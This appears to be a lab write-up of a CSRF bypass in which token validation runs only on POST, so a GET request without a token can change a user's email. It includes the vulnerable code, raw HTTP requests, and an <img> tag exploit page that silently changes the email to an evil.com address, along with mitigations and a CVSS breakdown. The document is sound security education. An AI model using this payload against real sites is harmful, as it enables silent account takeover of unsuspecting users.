# Title: CSRF Where Token Validation Depends on Request Method

# **Description**

The application implements CSRF tokens for `POST` requests to `/my-account/change-email`. A developer assumption — that only `POST` requests can change state — means the validation logic is gated by request method: when the method is `GET`, the CSRF token check is skipped entirely.

HTTP does not prevent `GET` requests from being state-changing on the server side. The application processes the `email` parameter regardless of method. An attacker can therefore convert the form submission to a `GET` request, drop the CSRF token, and deliver the malicious URL as an `<img src>` or `<script src>` — both of which trigger cross-origin `GET` requests without any user interaction beyond page load.

Vulnerable server-side logic:

```python
if request.method == "POST":
    validate_csrf_token(request.POST["csrf"])   # ← only checked on POST
change_email(request.params["email"])           # ← executed on GET too
```

# **Steps to Exploit**

1. Log in and intercept the **Change email** POST request in Burp Suite. Note the `csrf` token in the body.
2. Send the request to Repeater. Change the method from `POST` to `GET` and move the `email` parameter to the query string. Delete the `csrf` parameter entirely.
3. Send the modified `GET` request. Observe that the server returns a `302` redirect (success) — the token validation was bypassed.
4. Construct an `<img>` tag whose `src` is the malicious GET URL and deliver it via the Exploit Server:

```html
<img src="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned@evil.com">
```

5. When the victim loads the Exploit Server page, the browser fires the `GET` request, the server processes it without checking a CSRF token, and the email is changed.

# **Proof of Concept**

**Original POST request (with CSRF token):**

```
POST /my-account/change-email HTTP/2
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

email=original%40email.com&csrf=TOKEN_VALUE
```

**Converted GET request (CSRF token omitted — still succeeds):**

```
GET /my-account/change-email?email=pwned%40evil.com HTTP/2
Cookie: session=...
```

**Exploit payload (hosted on attacker Exploit Server):**

```html
<html>
  <body>
    <img src="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned@evil.com">
  </body>
</html>
```

The `<img>` tag fires a `GET` request silently on page load. No form, no click, no user interaction required.

**Screenshot 1 – Burp Repeater showing the successful GET request with no CSRF token:**

**Screenshot 2 – Exploit Server body containing the `<img>` tag payload:**

# **Impact**

- CSRF token protection is completely nullified by a one-character method change.
- Victim's email can be changed silently with a single image tag — no user interaction beyond page load.
- Account takeover via email change → password reset → login as victim.
- The silent `<img>` delivery means the victim sees a broken image at most; no suspicious prompts appear.
- Any other state-changing endpoint that applies the same conditional validation pattern is equally vulnerable.

# **Mitigation / Remediation**

1. Validate the CSRF token on **every state-changing request regardless of HTTP method**. Do not gate the check on `method == "POST"`.
2. Treat `GET` as a read-only method: no state changes (email updates, password changes, deletions) should be performable via `GET`. Enforce this at the routing or middleware layer.
3. Apply `SameSite=Strict` to session cookies — this prevents the cookie from being sent on cross-origin `GET` requests triggered by `<img>` or `<script>` tags.
4. Validate the `Origin` header server-side and reject requests from origins not in the allowlist.
5. Audit all state-changing endpoints for HTTP method override vulnerabilities (e.g., `_method=POST` parameters, `X-HTTP-Method-Override` headers).

# **CVSS Score**

CVSS v3.1 Score: **6.5 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Delivered via URL; no physical access required |
| Attack Complexity | Low | Method change is trivial; no brute-force or chaining needed |
| Privileges Required | None | Attacker needs no account on the target site |
| User Interaction | Required | Victim must visit the exploit page while logged in (single page load) |
| Scope | Unchanged | Impact confined to the victim's account on the target site |
| Confidentiality | None | No data read by the attacker |
| Integrity | High | Victim's email is silently modified, enabling account takeover |
| Availability | None | No service disruption |
